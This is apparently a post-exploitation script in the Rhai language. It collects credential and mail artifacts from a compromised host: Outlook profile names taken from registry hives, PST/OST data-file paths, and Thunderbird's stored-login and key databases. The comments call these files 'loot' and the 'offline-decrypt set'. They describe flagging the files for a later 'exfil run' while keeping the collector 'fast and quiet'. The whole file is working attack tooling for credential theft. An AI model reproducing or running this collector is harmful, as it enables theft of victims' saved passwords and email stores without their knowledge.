// recon_mail.rhai - mail-client credential/artifact collector.
//
// Outlook: profile names from the Messaging Subsystem / Office registry
// hives, plus PST/OST data-file inventory (credentials themselves
// live in Credential Manager - out of scope for the current
// native set; the artifacts are the loot).
// Thunderbird: profiles.ini walk, then per-profile NSS store files
// (logins.json + key4.db + cert9.db) - the offline-decrypt set.
//
// Output: {"mail": {"outlook_profiles": [...], "artifacts": [...], ...}}.
// Artifact contents are NOT pulled here; the JSON flags loot-worthy files for
// a follow-up hunter exfil run (keeps this collector fast and quiet).
//
// NOTE (rhai/sync): script `fn`s cannot mutate outer scope, so JSON assembly
// helpers are pure and all accumulation happens inline.

fn json_escape(s) {
    let out = "";
    for c in s {
        if c == '\\' { out += "\\\\"; }
        else if c == '"' { out += "\\\""; }
        else if c == '\n' { out += "\\n"; }
        else if c == '\r' { out += "\\r"; }
        else if c == '\t' { out += "\\t"; }
        else { out += c; }
    }
    out
}

fn artifact_json(client, kind, path, size) {
    "{\"client\":\"" + json_escape(client) + "\""
        + ",\"kind\":\"" + json_escape(kind) + "\""
        + ",\"path\":\"" + json_escape(path) + "\""
        + ",\"size\":" + size + "}"
}

let is_win = internal_env("OS") == "Windows_NT";
let sep = if is_win { "\\" } else { "/" };
let artifacts = "";
let acount = 0;
let oprofiles = "";
let ocount = 0;
let errors = "";

if is_win {
    // ── Outlook profile names (registry) ────────────────────────────────
    let profile_keys = [
        "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows Messaging Subsystem\\Profiles",
        "Software\\Microsoft\\Office\\16.0\\Outlook\\Profiles",
        "Software\\Microsoft\\Office\\15.0\\Outlook\\Profiles"
    ];
    for pk in profile_keys {
        let subs = internal_reg_enum_keys("HKCU", pk);
        if subs.starts_with("Error") { continue; }
        let i = 0;
        loop {
            let name = internal_json_get(subs, i.to_string());
            if name == "null" { break; }
            i += 1;
            if oprofiles.len() > 0 { oprofiles += ","; }
            oprofiles += "{\"name\":\"" + json_escape(name) + "\""
                + ",\"key\":\"" + json_escape(pk) + "\"}";
            ocount += 1;
        }
    }

    // ── Outlook data files ──────────────────────────────────────────────
    let ol_dir = internal_env("LOCALAPPDATA") + "\\Microsoft\\Outlook";
    let listing = internal_ls(ol_dir);
    if internal_json_get(listing, "error") == "null" {
        let i = 0;
        loop {
            let name = internal_json_get(listing, i.to_string() + ".name");
            if name == "null" { break; }
            let is_dir = internal_json_get(listing, i.to_string() + ".is_dir") == "true";
            i += 1;
            if is_dir { continue; }
            let ln = name.to_lower();
            if ln.ends_with(".ost") || ln.ends_with(".pst") {
                let p = ol_dir + "\\" + name;
                let size = parse_int(internal_file_size(p));
                if size >= 0 {
                    if artifacts.len() > 0 { artifacts += ","; }
                    artifacts += artifact_json("outlook", "datafile", p, size);
                    acount += 1;
                }
            }
        }
    }
}

// ── Thunderbird profiles.ini walk (both platforms) ──────────────────────

let tb_root = if is_win {
    internal_env("APPDATA") + "\\Thunderbird"
} else {
    internal_env("HOME") + "/.thunderbird"
};
let prof_ini = tb_root + sep + "profiles.ini";

if internal_exists(prof_ini) == "true" {
    let ini = internal_read(prof_ini);
    if !ini.starts_with("Error") {
        // Collect Path= lines (relative profile dirs).
        for line in ini.split("\n") {
            let t = line;
            t.trim();
            if t.starts_with("Path=") {
                let rel = t.sub_string(5, t.len() - 5);
                rel.trim();
                let pdir = tb_root + sep + rel;
                // NSS offline-decrypt set per profile.
                let nss = ["logins.json", "key4.db", "cert9.db", "pkcs11.txt"];
                for f in nss {
                    let p = pdir + sep + f;
                    if internal_exists(p) == "true" {
                        let size = parse_int(internal_file_size(p));
                        if size >= 0 {
                            if artifacts.len() > 0 { artifacts += ","; }
                            artifacts += artifact_json("thunderbird", "nss-store", p, size);
                            acount += 1;
                        }
                    }
                }
            }
        }
    }
} else {
    if errors.len() > 0 { errors += ","; }
    errors += "\"no thunderbird profiles.ini\"";
}

return "{\"mail\":{\"outlook_profile_count\":" + ocount
    + ",\"outlook_profiles\":[" + oprofiles + "]"
    + ",\"artifact_count\":" + acount
    + ",\"artifacts\":[" + artifacts + "]"
    + ",\"errors\":[" + errors + "]}}";
